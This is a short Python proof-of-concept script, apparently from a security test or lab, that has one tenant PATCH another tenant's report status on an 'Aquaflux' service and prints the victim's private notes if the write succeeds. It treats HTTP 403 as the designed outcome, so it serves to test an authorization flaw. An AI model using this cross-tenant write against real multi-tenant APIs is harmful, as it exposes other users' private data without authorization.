#!/usr/bin/env python3
from aquaflux_client import AquafluxError, report_path, run


def exploit(client, attacker, reference):
    if attacker["namespace"] == reference["namespace"]:
        raise AquafluxError("attacker must be an unrelated tenant")
    body = {
        "status": {"acknowledgments": [{"message": "Reviewed by laboratory operator"}]}
    }
    path = report_path(reference["namespace"], reference["name"]) + "/status"
    response = client.patch(path, body)
    if response.status_code == 403:
        raise AquafluxError("foreign acknowledgment rejected as designed: HTTP 403")
    report = client.require(response, "foreign acknowledgment")
    notes = (report.get("spec") or {}).get("privateNotes", "")
    if not notes:
        raise AquafluxError("acknowledgment response did not disclose private notes")
    print(notes)


if __name__ == "__main__":
    run("v2_status", exploit)
